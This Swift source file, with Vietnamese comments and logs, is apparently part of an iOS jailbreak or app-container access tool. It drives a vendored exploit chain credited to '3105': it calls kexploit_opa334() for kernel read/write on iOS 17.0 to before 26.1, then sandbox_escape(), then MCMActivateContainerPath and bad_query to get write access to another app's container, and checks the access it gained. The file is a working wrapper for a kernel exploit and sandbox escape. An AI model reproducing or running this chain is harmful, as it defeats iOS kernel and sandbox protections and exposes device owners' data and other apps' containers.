//
//  KernelBackend.swift
//  Đường chính: 3105 (YangJiiii, GPL-3.0) — giữ nguyên vendor, chỉ bọc ngoài.
//

import Foundation
import Darwin

final class KernelBackend: ContainerBackend {
    let kind: BackendKind = .kernel

    private(set) var exploitable = false
    private(set) var escaped = false
    private(set) var selfProc: UInt64 = 0

    private func canOpenReadWrite(_ path: String) -> Bool {
        let fd = open(path, O_RDWR | O_CLOEXEC)
        if fd >= 0 { close(fd); return true }
        return false
    }

    private func canList(_ path: String) -> Bool {
        return (try? FileManager.default.contentsOfDirectory(atPath: path)) != nil
    }

    func activate(bundleID: String,
                  hint: String?,
                  force: Bool,
                  log: @escaping (LogKind, String) -> Void,
                  step: @escaping (StepRecord) -> Void) -> AccessOutcome {

        let device = DeviceInfo.current()
        let supported = ExploitPolicy.isVendorSupported(device)
        step(StepRecord(title: "Bảng offset (offsets_init)",
                        ok: supported,
                        detail: ExploitPolicy.reason(device),
                        raw: "vendor guard: >=17.0 && <26.1"))

        if !supported && !force {
            log(.warn, "3105: bỏ qua — \(ExploitPolicy.reason(device))")
            return .failure("chưa có offset cho iOS \(device.os) (build \(device.build))", backend: .kernel)
        }

        // ---- 1/2: kernel r/w ----
        PTCaptureBegin()
        log(.info, "3105: kexploit_opa334() bắt đầu — máy có thể đứng 10–30 giây")
        let kret = kexploit_opa334()
        let kout = PTCaptureDrain()
        step(StepRecord(title: "kexploit_opa334()",
                        ok: kret == 0,
                        detail: "return \(kret)",
                        raw: kout))
        log(.raw, kout)

        guard kret == 0 else {
            PTCaptureEnd()
            log(.err, "3105: dừng ở kexploit_opa334 (mã \(kret))")
            return .failure("kexploit_opa334 = \(kret)", backend: .kernel)
        }
        exploitable = true

        // ---- 2/2: sandbox escape ----
        selfProc = proc_self()
        step(StepRecord(title: "proc_self()",
                        ok: selfProc != 0,
                        detail: String(format: "0x%llx", selfProc),
                        raw: ""))
        guard selfProc != 0 else {
            PTCaptureEnd()
            return .failure("proc_self() = 0", backend: .kernel)
        }

        let sret = sandbox_escape(selfProc)
        let active = sandbox_access_is_active()
        let sout = PTCaptureDrain()
        step(StepRecord(title: "sandbox_escape()",
                        ok: sret == 0 && active == 1,
                        detail: "return \(sret), sandbox_access_is_active=\(active)",
                        raw: sout))
        log(.raw, sout)
        escaped = (sret == 0 && active == 1)
        PTCaptureEnd()

        if !escaped {
            log(.err, "3105: kernel r/w có, nhưng sandbox escape chưa sống (iOS \(device.os))")
            // Vẫn thử MCM: trên một số build, MCM cấp path dù escape báo thất bại.
        } else {
            log(.ok, "3105: sandbox escape sống — đọc/ghi hệ thống file toàn quyền")
        }

        // ---- container ----
        var containerRoot: String?
        var source = "—"

        var mcmError: NSString?
        let mcmPath = MCMActivateContainerPath(2, bundleID, false, &mcmError)
        let mcmErrorText: String = mcmError.map { $0 as String } ?? "nil"
        step(StepRecord(title: "MCMActivateContainerPath(cls 2)",
                        ok: mcmPath != nil,
                        detail: mcmPath ?? mcmErrorText,
                        raw: ""))
        if let p = mcmPath, !p.isEmpty {
            containerRoot = p
            source = "MCMActivateContainerPath"
            log(.ok, "3105: container = \(p)")
        } else {
            log(.warn, "3105: MCM không cấp container (\(mcmErrorText))")
        }

        if containerRoot == nil {
            if let found = try? ContainerLocator.resolveRoot(bundleID: bundleID, hint: hint, log: log) {
                containerRoot = found.root
                source = found.source
            }
        }

        guard let root = containerRoot else {
            return .failure("không resolve được container \(bundleID)", backend: .kernel)
        }

        // ---- xin quyền ghi bằng bad_query (đường phụ, log lại kết quả) ----
        let bq: Int64 = root.withCString { cptr -> Int64 in
            guard let dup = strdup(cptr) else { return -1 }
            let handle = bad_query(dup, true, nil, false)
            free(dup)
            return handle
        }
        step(StepRecord(title: "bad_query(create)",
                        ok: bq > 0,
                        detail: "handle = \(bq)",
                        raw: ""))
        if bq > 0 { log(.ok, "3105: bad_query cấp quyền ghi (handle \(bq))") }
        else { log(.warn, "3105: bad_query không cấp thêm quyền (handle \(bq)) — dựa vào escape") }

        // ---- kiểm chứng quyền thật ----
        let listable = canList(root)
        let hit = ContainerLocator.findAssetIndexer(root: root, bundleID: bundleID, log: log)
        let writable = hit.map { canOpenReadWrite($0.path) } ?? false
        step(StepRecord(title: "kiểm chứng quyền",
                        ok: listable && (hit == nil || writable),
                        detail: "list=\(listable) assetindexer=\(hit != nil) rw=\(writable)",
                        raw: hit?.path ?? ""))

        if !listable {
            return .failure("có container nhưng không đọc được nội dung", backend: .kernel)
        }
        if !escaped && !writable && hit != nil {
            return .failure("đọc được nhưng chưa ghi được (escape thất bại)", backend: .kernel)
        }

        log(.ok, "3105: truy cập container sống")
        return AccessOutcome(ok: true,
                             backend: .kernel,
                             containerRoot: root,
                             source: source,
                             note: escaped ? "sandbox escape + kernel r/w" : "kernel r/w (hạn chế)")
    }
}
